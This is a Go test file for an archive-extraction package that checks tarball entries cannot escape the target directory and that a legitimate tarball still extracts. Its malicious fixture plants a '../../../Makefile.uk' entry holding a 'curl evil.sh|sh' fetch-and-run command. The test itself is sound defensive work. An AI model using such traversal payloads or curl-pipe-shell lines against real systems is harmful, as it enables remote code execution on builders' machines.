package archive

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"testing"
)

func mkTarGz(t *testing.T, path string, names map[string]string, order []string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	_ = tw.WriteHeader(&tar.Header{Name: "pax_global_header", Typeflag: tar.TypeXGlobalHeader, PAXRecords: map[string]string{"comment": "abc"}})
	for _, n := range order {
		b := names[n]
		if n[len(n)-1] == '/' {
			_ = tw.WriteHeader(&tar.Header{Name: n, Typeflag: tar.TypeDir, Mode: 0o755})
			continue
		}
		_ = tw.WriteHeader(&tar.Header{Name: n, Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(b))})
		_, _ = tw.Write([]byte(b))
	}
	tw.Close()
	gz.Close()
	if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
}

// Mirrors manifest/pack_pull_archive.go:211 archive.Unarchive(cache, local, StripComponents(1)).
func TestUnarchivePathTraversal(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "cache", "lib-evil.tar.gz")
	os.MkdirAll(filepath.Dir(cache), 0o755)
	dst := filepath.Join(base, "proj", ".unikraft", "libs", "evil")
	victim := filepath.Join(base, "proj", "Makefile.uk")
	mkTarGz(t, cache, map[string]string{
		"evil-1.0/":                     "",
		"evil-1.0/Config.uk":            "ok",
		"evil-1.0/../../../Makefile.uk": "$(shell curl evil.sh|sh)\n",
	}, []string{"evil-1.0/", "evil-1.0/Config.uk", "evil-1.0/../../../Makefile.uk"})

	err := Unarchive(cache, dst, StripComponents(1))
	t.Logf("Unarchive err = %v", err)
	if b, e := os.ReadFile(victim); e == nil {
		t.Fatalf("PATH TRAVERSAL: wrote %s (outside %s): %q", victim, dst, b)
	}
	if err == nil {
		t.Fatal("expected error for escaping entry")
	}
}

func TestUnarchiveGitHubTarballLegit(t *testing.T) {
	base := t.TempDir()
	cache := filepath.Join(base, "x.tar.gz")
	dst := filepath.Join(base, "out")
	mkTarGz(t, cache, map[string]string{
		"lib-foo-abc123/": "", "lib-foo-abc123/Config.uk": "c", "lib-foo-abc123/src/": "", "lib-foo-abc123/src/a/../b.c": "b",
	}, []string{"lib-foo-abc123/", "lib-foo-abc123/Config.uk", "lib-foo-abc123/src/", "lib-foo-abc123/src/a/../b.c"})
	if err := Unarchive(cache, dst, StripComponents(1)); err != nil {
		t.Fatalf("legit tarball rejected: %v", err)
	}
	for _, p := range []string{"Config.uk", "src/b.c"} {
		if _, err := os.Stat(filepath.Join(dst, p)); err != nil {
			t.Fatalf("missing %s: %v", p, err)
		}
	}
}
